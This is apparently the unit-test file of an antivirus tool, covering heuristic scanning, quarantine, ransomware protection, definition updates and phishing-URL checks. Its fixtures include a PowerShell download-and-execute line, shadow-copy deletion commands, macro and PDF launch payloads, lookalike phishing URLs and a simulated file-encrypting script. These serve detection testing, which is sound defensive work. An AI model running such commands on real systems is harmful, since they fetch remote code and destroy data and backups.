import hashlib
import io
import json
import os
import subprocess
import sys
import tempfile
import time
import unittest
import zipfile
from pathlib import Path

from shieldbot import definitions, heuristics, procutil
from shieldbot.backup import BackupStore
from shieldbot.definition_update import activate, latency, rollback
from shieldbot.engine import Engine
from shieldbot.journal import Journal
from shieldbot.phishing import check
from shieldbot.quarantine import Quarantine, QuarantineError
from shieldbot.ransomware import RansomwareShield, plant_canaries
from shieldbot.reputation import Reputation

EICAR = bytes.fromhex(
    "58354f2150254041505b345c505a58353428505e2937434329377d244549434152"
    "2d5354414e444152442d414e544956495255532d544553542d46494c452124482b482a"
)


class Folder(unittest.TestCase):
    def setUp(self):
        temp = tempfile.TemporaryDirectory()
        self.addCleanup(temp.cleanup)
        self.root = Path(temp.name).resolve()
        self.state = self.root / "state"


class HeuristicTests(Folder):
    def test_scripts_and_disguises(self):
        cases = {
            "update.ps1": b"IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.2/a')",
            "photo.jpg.exe": b"MZ" + b"\0" * 300,
            "clean.ps1": b"Get-ChildItem C:\\Users | Sort-Object Length",
            "wipe.bat": b"vssadmin delete shadows /all /quiet\r\nbcdedit /set {default} recoveryenabled No",
            "notes.txt": b"Shopping list: milk, eggs, bread",
        }
        verdicts = {name: heuristics.analyze(name, data).verdict for name, data in cases.items()}
        self.assertEqual(verdicts["update.ps1"], "suspicious")
        self.assertEqual(verdicts["photo.jpg.exe"], "suspicious")
        self.assertEqual(verdicts["wipe.bat"], "malicious")
        self.assertEqual(verdicts["clean.ps1"], "clean")
        self.assertEqual(verdicts["notes.txt"], "clean")

    def test_macro_documents(self):
        buffer = io.BytesIO()
        with zipfile.ZipFile(buffer, "w") as archive:
            archive.writestr("[Content_Types].xml", "<Types/>")
            archive.writestr("word/vbaProject.bin", b"Attribute VB_Name\0Sub AutoOpen()\0Shell(\"powershell -w hidden\")")
        self.assertEqual(heuristics.analyze("invoice.docm", buffer.getvalue()).verdict, "suspicious")

    def test_pdf_forms_are_not_flagged(self):
        form = b"%PDF-1.7\n1 0 obj<</OpenAction 5 0 R/AcroForm<</Fields[]>>>>endobj 5 0 obj<</S/JavaScript/JS(calc())>>endobj"
        self.assertEqual(heuristics.analyze("receipt.pdf", form).verdict, "clean")
        hidden = b"%PDF-1.4\n1 0 obj<</OpenAction<</S/J#61vaScript/JS(app.alert(1))>>>>endobj"
        self.assertEqual(heuristics.analyze("receipt.pdf", hidden).verdict, "suspicious")
        dropper = b"%PDF-1.4\n1 0 obj<</OpenAction<</S/Launch/F(cmd.exe)>>>>endobj"
        self.assertEqual(heuristics.analyze("receipt.pdf", dropper).verdict, "malicious")

    def test_system_binaries_stay_clean(self):
        for path in ("/bin/sh", "/usr/bin/env", sys.executable):
            if os.path.exists(path):
                self.assertEqual(Engine().scan_file(os.path.realpath(path)).verdict, "clean", path)


class EngineTests(Folder):
    def test_signature_large_file_and_cache(self):
        reputation = Reputation(self.state)
        self.addCleanup(reputation.close)
        engine = Engine(reputation=reputation)
        sample = self.root / "eicar.com"
        sample.write_bytes(EICAR)
        verdict = engine.scan_file(sample)
        self.assertTrue(verdict.blocking)
        self.assertEqual(verdict.signatures, ["selftest.eicar"])
        big = self.root / "video.mp4"
        with open(big, "wb") as stream:
            stream.write(b"\0\0\0\x18ftypmp42")
            stream.truncate(40 * 1024 * 1024)
        result = engine.scan_file(big)
        self.assertEqual(result.verdict, "clean")
        self.assertEqual(result.size, 40 * 1024 * 1024)
        self.assertEqual(engine.scan_file(big).sha256, result.sha256)
        reputation.trust(verdict.sha256, "allowed")
        self.assertFalse(engine.scan_file(sample).blocking)

    def test_archive_members(self):
        buffer = io.BytesIO()
        with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as archive:
            archive.writestr("readme.txt", "hello")
            archive.writestr("tools/eicar.com", EICAR)
        target = self.root / "bundle.zip"
        target.write_bytes(buffer.getvalue())
        verdict = Engine().scan_file(target)
        self.assertTrue(verdict.blocking)
        self.assertEqual(verdict.member, "tools/eicar.com")


class QuarantineTests(Folder):
    def test_isolate_restore_and_journal(self):
        journal = Journal(self.state)
        reputation = Reputation(self.state)
        self.addCleanup(reputation.close)
        vault = Quarantine(self.state, journal=journal, reputation=reputation)
        self.addCleanup(vault.close)
        sample = self.root / "tool.exe"
        content = os.urandom(2 * 1024 * 1024 + 17)
        sample.write_bytes(content)
        os.chmod(sample, 0o750)
        record = vault.isolate(sample, dict(verdict="malicious", score=90, reasons=[dict(indicator="test")]))
        self.assertFalse(sample.exists())
        self.assertNotIn(content[:64], (vault.items / f"{record}.bin").read_bytes())
        self.assertEqual(vault.list()[0]["id"], record)
        restored = Path(vault.restore(record))
        self.assertEqual(restored.read_bytes(), content)
        self.assertEqual(restored.stat().st_mode & 0o777, 0o750)
        self.assertEqual(reputation.trust_of(hashlib.sha256(content).hexdigest()), "allowed")
        with self.assertRaises(QuarantineError):
            vault.restore(record)
        self.assertEqual([e["action"] for e in journal.entries()], ["restore", "quarantine"])
        self.assertTrue(journal.verify()["valid"])
        log = self.state / "journal.jsonl"
        log.write_text(log.read_text().replace('"restore"', '"deleted"'))
        self.assertFalse(Journal(self.state).verify()["valid"])

    def test_tampered_container_is_rejected(self):
        vault = Quarantine(self.state)
        self.addCleanup(vault.close)
        sample = self.root / "a.bin"
        sample.write_bytes(b"payload" * 1000)
        record = vault.isolate(sample, dict(verdict="malicious"))
        blob = vault.items / f"{record}.bin"
        data = bytearray(blob.read_bytes())
        data[40] ^= 1
        blob.write_bytes(bytes(data))
        with self.assertRaises(Exception):
            vault.restore(record)
        self.assertFalse(sample.exists())


@unittest.skipUnless(sys.platform == "linux", "uses Linux process inspection")
class RansomwareTests(Folder):
    def build(self):
        self.backup = BackupStore(self.state)
        self.addCleanup(self.backup.close)
        files = []
        for folder in ("a", "b"):
            (self.root / folder).mkdir()
            for index in range(8):
                photo = self.root / folder / f"photo{index}.jpg"
                photo.write_bytes(b"\xff\xd8\xff\xe0" + os.urandom(6000))
                note = self.root / folder / f"note{index}.txt"
                note.write_text("quarterly figures " * 200)
                files += [photo, note]
        shield = RansomwareShield(self.backup)
        for path in files:
            shield.baseline(path)
        return shield, files

    def test_bulk_import_is_not_ransomware(self):
        shield, _ = self.build()
        for index in range(80):
            photo = self.root / "a" / f"IMG_{index:04}.jpg"
            photo.write_bytes(b"\xff\xd8\xff\xe1" + os.urandom(20000))
            self.assertIsNone(shield.event("added", photo))
        archive = self.root / "b" / "backup.zip"
        archive.write_bytes(b"PK\x03\x04" + os.urandom(50000))
        self.assertIsNone(shield.event("added", archive))
        self.assertFalse(shield.incidents)

    def test_encrypting_process_is_stopped_and_files_restored(self):
        shield, files = self.build()
        originals = {path: path.read_bytes() for path in files}
        shield.sample_counters()
        script = ("import os, sys, time\nhandles = []\nfor name in sys.argv[1:]:\n"
                  "    h = open(name, 'r+b'); h.write(os.urandom(os.path.getsize(name))); h.flush(); handles.append(h)\n"
                  "time.sleep(60)\n")
        process = subprocess.Popen([sys.executable, "-c", script, *map(str, files)])
        self.addCleanup(process.kill)
        deadline = time.monotonic() + 10
        while time.monotonic() < deadline and any(path.read_bytes() == originals[path] for path in files):
            time.sleep(0.05)
        incident = None
        for path in files:
            incident = shield.event("modified", path) or incident
            if incident:
                break
        self.assertIsNotNone(incident)
        process.wait(timeout=5)
        self.assertEqual(process.returncode, -9)
        for path in files:
            self.assertEqual(path.read_bytes(), originals[path], path)

    def test_canary_triggers_alone(self):
        shield, _ = self.build()
        canary, _ = plant_canaries(self.root / "a")
        self.assertIsNone(shield.event("added", canary))
        canary.write_bytes(os.urandom(4096))
        self.assertIsNotNone(shield.event("modified", canary))


@unittest.skipUnless(sys.platform == "linux", "uses Linux process inspection")
class ProcessGateTests(unittest.TestCase):
    def test_own_ancestors_are_never_stopped(self):
        lineage = procutil.ancestors(os.getpid())
        self.assertIn(os.getppid(), lineage)
        for pid in lineage:
            self.assertTrue(procutil.protected(pid), pid)

    def test_shell_children_are_not_paused(self):
        shell = subprocess.Popen(["sh", "-c", "sleep 30; true"])
        self.addCleanup(shell.kill)
        child = None
        deadline = time.monotonic() + 5
        while child is None and time.monotonic() < deadline:
            child = next((pid for pid in procutil.pids() if procutil.parent(pid) == shell.pid), None)
            time.sleep(0.02)
        self.assertIsNotNone(child)
        self.assertFalse(procutil.pausable(child))
        self.assertTrue(procutil.pausable(shell.pid))
        os.kill(child, 9)


class UpdateTests(Folder):
    def test_delta_rollback_and_latency(self):
        raw = (definitions.DATA / "baseline.json").read_bytes()
        doc = json.loads(raw)
        doc["version"] += 1
        doc["rules"].append(dict(id="test.new", sha256="b" * 64, meaning="m", source="s", published=time.time() - 90))
        doc["revoked"] = ["selftest.eicar"]
        delta, canonical = definitions.make_delta(raw, json.dumps(doc).encode())
        rebuilt, pack = definitions.apply_delta(raw, delta)
        self.assertEqual(rebuilt, canonical)
        self.assertNotIn("selftest.eicar", {r["id"] for r in pack.hashes.values()})
        self.state.mkdir()
        activate(self.state, rebuilt)
        self.assertEqual(latency(self.state)["rules"], 1)
        self.assertGreaterEqual(latency(self.state)["median_seconds"], 89)
        self.assertEqual(rollback(self.state), (doc["version"], doc["version"] - 1))
        self.assertEqual(definitions.current(self.state).version, doc["version"] - 1)
        with self.assertRaises(ValueError):
            activate(self.state, rebuilt)
        with self.assertRaises(ValueError):
            definitions.apply_delta(rebuilt, delta)


class PhishingTests(unittest.TestCase):
    def test_impersonation_and_official_sites(self):
        for url in ("https://paypal.com.secure-login.xyz/verify", "http://paypa1.com/login",
                    "https://xn--pypal-4ve.com/", "https://hdfcbank-netbanking.web.app/login",
                    "https://instagram.com.verify-account.top", "https://faceb00k-login.ml/"):
            self.assertEqual(check(url)["verdict"], "dangerous", url)
        for url in ("https://www.paypal.com/signin", "https://accounts.google.com/", "https://groups.google.com",
                    "https://onlinesbi.sbi/", "https://github.com/", "https://en.wikipedia.org/wiki/Phishing",
                    "https://upsales.com", "https://münchen.de"):
            self.assertEqual(check(url)["verdict"], "safe", url)
        self.assertEqual(check("javascript:alert(1)")["verdict"], "dangerous")
        for url in ("https://pay-pal-secure.com/login", "https://micr0soft-support.net", "https://wh4tsapp-web.site"):
            self.assertNotEqual(check(url)["verdict"], "safe", url)

    def test_extension_and_android_share_brand_data(self):
        root = Path(__file__).resolve().parents[1]
        source = (root / "shieldbot/data/brands.json").read_bytes()
        self.assertEqual((root / "browser-extension/brands.json").read_bytes(), source)


if __name__ == "__main__":
    unittest.main()
